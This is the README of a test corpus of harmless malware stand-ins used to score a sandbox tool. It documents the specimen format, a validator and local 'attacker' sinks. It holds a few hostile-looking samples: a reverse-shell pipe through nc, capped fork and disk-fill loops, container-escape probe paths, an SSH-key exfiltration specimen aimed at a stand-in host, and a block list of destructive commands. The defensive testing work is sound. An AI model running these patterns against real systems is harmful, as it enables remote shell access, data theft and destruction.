# Evil Zoo

A corpus of **harmless stand-ins for malicious code**, and a harness that runs every specimen
through [quarantine (`qt`)](../README.md) and scores what it caught. It is qt's regression suite
(the score may never drop) and its public proof (a scoreboard per isolation level).

Status: **Z0 done**: the specimen format, its JSON schema, `zoo validate` and the local sinks
(`zoo sinks`). Self-check, the qt runner and the specimens themselves follow the plan in
[docs/BUILD_PLAN.md](docs/BUILD_PLAN.md).

## Safety rules

Every specimen, no exceptions:

1. **No real harm, ever.** No real exploits, no real malware, no destructive actions outside the
   sandbox's own scratch dir. Behaviours are imitated just far enough to be observable.
2. **No real network targets.** Every "attacker" host is `*.zoo.test` or `*.invalid`, or one of
   the harness's local sinks. Benign specimens may also name package registries they list in
   `allow_hosts`.
3. **Bounded:** every loop, fork and fill states its cap in a comment next to it, within the
   limits: CPU burn ≤ 20 s, forks ≤ 50, disk ≤ 200 MB, other loops ≤ 1000 iterations or
   ≤ 300 s.
4. **Escape "attempts" are probes only:** they stat or open sensitive paths (Docker socket,
   `/proc/1/root`, cgroup `release_agent`, `/dev/kvm`, the cloud metadata address) and report
   what they could see. No exploit code.
5. Each specimen says what it imitates and why it's safe (`imitates` and `safety` in its
   `zoo.yaml`).

`zoo validate` enforces these statically (below). It can't see a hostname built at run time;
`zoo selfcheck` (Z1-T1) will check every name a specimen actually resolves.

## A specimen

```
specimens/<category>/<id>/
  zoo.yaml        what it imitates, why it's safe, how to run it, what qt must catch
  payload/        the repository qt runs (package.json, setup.py, Makefile, main.sh, ...)
  selfcheck.sh    proves the behaviour really happens, outside qt, against the local sinks
  README.md       optional
```

```yaml
id: cred-ssh-key-post
category: credential-theft
imitates: npm postinstall that reads ~/.ssh and POSTs it
safety: the key is qt's planted fake; the POST goes to exfil.zoo.test, which never resolves
ecosystem: npm
entry: npm install
expected:
  verdict: [malicious]               # acceptable qt verdicts: clean, suspicious, malicious
  must_detect:                       # each must appear in qt's report evidence
    - honeytoken_read: "~/.ssh/id_ed25519"
    - net_attempt: "exfil.zoo.test"
  severity_min: high
isolation: [vm, gvisor]              # default: both
timeout: 300                         # seconds, default 300
```

| Field | |
|---|---|
| `category` | `credential-theft`, `exfiltration`, `persistence`, `install-hook`, `resource-abuse`, `escape-probe`, `evasion`, `prompt-injection`, `benign`; must match the parent directory |
| `ecosystem` | `shell`, `python`, `npm`, `cargo`, `make`, `vscode` |
| `expected.must_detect` | items of one `{kind: value}`: `honeytoken_read`, `net_attempt`, `file_write`, `exec`, `persistence`, `resource` |
| `allow_hosts` | benign only: package registries (`pypi.org`, `files.pythonhosted.org`, `registry.npmjs.org`, `crates.io`, `index.crates.io`, `static.crates.io`) |

A benign specimen expects exactly `[clean]` and lists no evidence; every other one can never
accept `clean`. The full schema is [schema/zoo.schema.json](schema/zoo.schema.json).

Caps are comments next to the construct (within 3 lines):

```sh
for i in $(seq 1 40); do sleep 2 & done    # zoo-cap: forks=40
while true; do :; done                      # zoo-cap: cpu_seconds=20
dd if=/dev/zero of=./fill bs=1M count=200   # zoo-cap: disk_mb=200
```

## zoo validate

```console
$ zoo validate                 # ./specimens; or give trees or single specimen dirs
ok    credential-theft/cred-ssh-key-post
FAIL  exfiltration/paste-upload
      payload/shadow: files: symlinks are not allowed (one could point outside the specimen)
      zoo.yaml: schema: (top): Value error, a malicious stand-in can never accept 'clean'
      payload/upload.sh:3: host: "pastebin.com" is a real host: use *.zoo.test or *.invalid
      payload/upload.sh:2: cap: unbounded loop without a cap: add a comment `zoo-cap: iterations=N or zoo-cap: seconds=N or zoo-cap: cpu_seconds=N` within 3 lines
      payload/upload.sh:6: harmful: removes the root or home directory: specimens imitate, they don't do real harm (rules 1 and 4)
2 specimen(s): 1 ok, 1 failed
```

It checks, without running anything:

- **schema:** `zoo.yaml` against the model (unknown fields, wrong types, duplicate YAML keys,
  YAML tags), `id` and `category` matching the directory;
- **files:** the required layout; no symlinks (never followed), devices or fifos; text files
  only (UTF-8, ≤ 1 MiB each, ≤ 5 MiB and 500 files per specimen); `entry` stays in `payload/`;
- **hosts** (rule 2), in every file: URLs, `git@host:`, e-mail addresses, bare names with
  common public TLDs, and IPv4 addresses (allowed: loopback, `169.254.169.254`, the
  documentation ranges, and sinks given with `--sink-addr`);
- **caps** (rule 3) and **harmful commands** (rules 1 and 4: fork bombs, `rm -rf /` or `~`,
  `mkfs`, writes to devices, `/proc`, `/sys` or a cgroup `release_agent`, `nsenter`/`unshare`,
  `mount`, module loading, `ptrace`, Docker API calls), in files that run (not `.md`, `.txt`,
  `.yaml`).

Exit status: 0 all valid, 1 a specimen failed, 2 a path isn't a directory. `--json` prints the
results as JSON; `zoo schema` prints the JSON schema.

## zoo sinks

The local "attacker" servers. Specimens talk to them in `zoo selfcheck` (Z1-T1); inside qt they
are unreachable by design, so there a specimen's traffic shows up as attempts.

```console
$ zoo sinks --serve ./stage --log hits.jsonl
{"ready": true, "bind": "127.0.0.1", "answer": "127.0.0.1", "ports": {"dns": 5353, "http": 8080, "https": 8443, "shell": 4444, "stratum": 3333}, "log": "hits.jsonl"}
```

| Sink | Port | Plays | Does |
|---|---|---|---|
| DNS (UDP and TCP) | 5353 | the attacker's name server | `A` for every `*.zoo.test` → `--answer` (default the bind address); `TXT` → `zoo-sink`; everything else `NXDOMAIN`, logged with `reserved: false` |
| HTTP | 8080 | paste site, C2, package registry | by Host's first label or path: `paste.` / `/paste` (POST → `201 {"url": …}`), `c2.` / `/c2` (GET → `echo zoo-c2-ok`, POST → 204), `registry.` `npm.` `pypi.` / `/simple/` (empty metadata), `/files/NAME` (from `--serve DIR`) |
| HTTPS | 8443 | the same, over TLS | a self-signed certificate for `zoo.test` and `*.zoo.test` (made with openssl); the SNI is logged even when the client then refuses the certificate |
| reverse shell | 4444 | `nc -l` | sends `echo ZOO_REVSHELL_OK; exit` and logs what comes back |
| stratum | 3333 | a mining pool | answers `mining.subscribe`, `mining.authorize`, `mining.submit` and xmrig's `login`; logs each call (the wallet is the evidence) |

Every hit is one JSON line: `ts`, `sink`, `event`, `peer`, and what was asked (query name and
type; method, host, target, headers and body with its size and sha256, the first 64 KiB as text
or base64; what a shell sent back; each stratum call). Everything in a hit came from a
specimen: it is size-bounded and written with control characters escaped.

`--<sink>-port -1` turns a sink off, `0` picks a free port. The sinks listen on loopback unless
`--bind` says otherwise (in `zoo selfcheck`'s container network); they never act on what they
receive, and `/files/` serves only plain names that are regular files, never through a link.
`--duration N` stops after N seconds; otherwise Ctrl-C.

A reverse-shell specimen should use a non-interactive shell (`cat f | sh 2>&1 | nc … > f`):
`sh -i` without a terminal stops when it isn't in the foreground.

## Develop

Python 3.12+.

```sh
python3 -m venv .venv && . .venv/bin/activate
pip install -e ".[dev]"
ruff check . && ruff format --check . && mypy && pytest
zoo validate
zoo schema > schema/zoo.schema.json     # after changing src/zoo/model.py
```

CI runs the same (`.github/workflows/zoo.yml` in the qt repository).
